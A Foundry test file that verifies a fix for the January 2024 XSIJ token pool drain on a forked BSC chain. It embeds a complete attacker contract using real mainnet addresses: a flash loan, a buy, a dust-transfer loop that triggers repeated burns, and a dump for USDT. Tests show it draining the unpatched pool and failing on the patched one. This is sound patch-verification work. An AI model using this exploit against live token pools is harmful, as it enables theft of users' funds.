// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the XSIJ (GGGTOKEN, Jan 2024) pool drain.
//
// The fix (patch/fix.diff): autoBurnLiquidityPairTokens() sets removePoolAmount = 0 right
// after burning it out of the pair, so the early-LP-removal penalty is burned once instead
// of on every later sell. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/GGGTOKEN.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-01-XSIJ_exp --match-path test/XSIJ_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IXSIJ is IERC20Min {
    function removePoolAmount() external view returns (uint256);
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDPP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IXSIJ constant XSIJ = IXSIJ(0x31bfA137C76561ef848c2af9Ca301b60451CaAC0);
address constant PAIR = 0xf43Fd71f404CC450c470d42E3F478a6D38C96311;
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IDPP constant DPP = IDPP(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);
IERC20Min constant USDT = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
address constant DEAD = 0x000000000000000000000000000000000000dEaD;

/// The DeFiHackLabs attack from test/XSIJ_exp.sol (testExploit + DPPFlashLoanCall), moved
/// into its own contract so it can run against both versions. Profit stays in this contract.
contract XSIJAttacker {
    function run() external {
        DPP.flashLoan(0, 100_000_000_000_000_000_000_000, address(this), new bytes(0x123));
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata) external {
        USDT.approve(address(ROUTER), 100_000 * 1e18);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(XSIJ);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            100_000 * 1e18, 0, path, address(this), block.timestamp + 100
        );
        uint256 i;
        while (XSIJ.balanceOf(PAIR) > 1800 * 1e18) {
            XSIJ.transfer(PAIR, 1);
            i++;
        }
        XSIJ.approve(address(ROUTER), 10_111_100_000 * 1e18);
        address[] memory path2 = new address[](2);
        path2[0] = address(XSIJ);
        path2[1] = address(USDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            XSIJ.balanceOf(address(this)), 0, path2, address(this), block.timestamp + 100
        );
        USDT.transfer(msg.sender, quoteAmount);
    }
}

contract XSIJPatchTest is Test {
    // The Playground runs the attack with a 60M gas limit (gasLimits.attack in the PoC config).
    uint256 constant ATTACK_GAS = 60_000_000;
    string constant PATCHED_RUNTIME = "patch/runtime/0x31bfa137c76561ef848c2af9ca301b60451caac0.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 35_702_095);
        vm.label(address(XSIJ), "XSIJ");
        vm.label(PAIR, "XSIJ/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(address(XSIJ), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint256 rXsij, uint256 rUsdt) {
        (uint112 r0, uint112 r1,) = IPair(PAIR).getReserves(); // token0 = XSIJ, token1 = USDT
        return (r0, r1);
    }

    /// Control: the unpatched token lets the dust loop drain the pool's USDT.
    function test_vulnerable_dustSellsDrainPool() public {
        (, uint256 usdtBefore) = _reserves();
        XSIJAttacker attacker = new XSIJAttacker();
        (bool ok,) = address(attacker).call{gas: ATTACK_GAS}(abi.encodeCall(XSIJAttacker.run, ()));
        assertTrue(ok, "attack should succeed on the original code");
        (, uint256 usdtAfter) = _reserves();
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", USDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pair USDT reserve before", usdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT reserve after", usdtAfter, 18);
        assertGt(USDT.balanceOf(address(attacker)), 50_000 ether, "vulnerable pool should be drained");
    }

    /// The same attack against the patched token: the burn fires once, the pair keeps its XSIJ,
    /// the dust loop never reaches the dump and the whole flash-loan transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 xsijBefore, uint256 usdtBefore) = _reserves();
        uint256 pending = XSIJ.removePoolAmount();
        uint256 pairUsdtBalBefore = USDT.balanceOf(PAIR);
        XSIJAttacker attacker = new XSIJAttacker();

        (bool ok,) = address(attacker).call{gas: ATTACK_GAS}(abi.encodeCall(XSIJAttacker.run, ()));
        assertFalse(ok, "attack must revert (dust loop never ends)");

        (uint256 xsijAfter, uint256 usdtAfter) = _reserves();
        emit log_named_decimal_uint("patched: pending removePoolAmount", pending, 18);
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair USDT reserve after", usdtAfter, 18);
        emit log_named_decimal_uint("patched: pair XSIJ reserve after", xsijAfter, 18);
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(usdtAfter, usdtBefore, "USDT reserve untouched");
        assertEq(xsijAfter, xsijBefore, "XSIJ reserve untouched");
        assertEq(USDT.balanceOf(PAIR), pairUsdtBalBefore, "pair USDT balance untouched");
        assertEq(XSIJ.removePoolAmount(), pending, "reverted tx leaves the pending penalty as it was");
    }

    /// Without the attacker's gas cap: the burn fires on the first dust sell only and
    /// later sells leave the pair's XSIJ reserve alone.
    function test_patched_dustSellsBurnOnlyOnce() public {
        _applyPatch();
        address alice = makeAddr("alice");
        _buy(alice, 1_000 ether);
        uint256 pending = XSIJ.removePoolAmount();
        assertGt(pending, 800 ether, "fork state has a pending burn");

        (uint256 r0Before,,) = IPair(PAIR).getReserves();
        vm.prank(alice);
        XSIJ.transfer(PAIR, 1);
        (uint256 r0Mid,,) = IPair(PAIR).getReserves();
        assertEq(XSIJ.removePoolAmount(), 0, "accumulator consumed");
        assertApproxEqAbs(r0Before - r0Mid, pending, 1e6, "first sell burns the pending amount once");

        for (uint256 k; k < 20; k++) {
            vm.prank(alice);
            XSIJ.transfer(PAIR, 1);
        }
        (uint256 r0After,,) = IPair(PAIR).getReserves();
        assertGe(r0After, r0Mid, "later dust sells burn nothing from the pair");
        emit log_named_decimal_uint("burned once", r0Before - r0Mid, 18);
    }

    /// Honest trading still works on the patched token: buy, then sell back for USDT.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address bob = makeAddr("bob");
        _buy(bob, 1_000 ether);
        uint256 got = XSIJ.balanceOf(bob);
        assertGt(got, 0, "bob received XSIJ");

        vm.startPrank(bob);
        XSIJ.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(XSIJ);
        path[1] = address(USDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(got / 2, 0, path, bob, block.timestamp);
        vm.stopPrank();

        assertGt(USDT.balanceOf(bob), 0, "bob sold XSIJ for USDT");
        assertEq(XSIJ.removePoolAmount(), 0, "the pending burn ran once during the sell");
        emit log_named_decimal_uint("bob XSIJ bought", got, 18);
        emit log_named_decimal_uint("bob USDT from selling half", USDT.balanceOf(bob), 18);
    }

    function _buy(address who, uint256 usdtIn) internal {
        deal(address(USDT), who, usdtIn);
        vm.startPrank(who);
        USDT.approve(address(ROUTER), usdtIn);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(XSIJ);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(usdtIn, 0, path, who, block.timestamp);
        vm.stopPrank();
    }
}
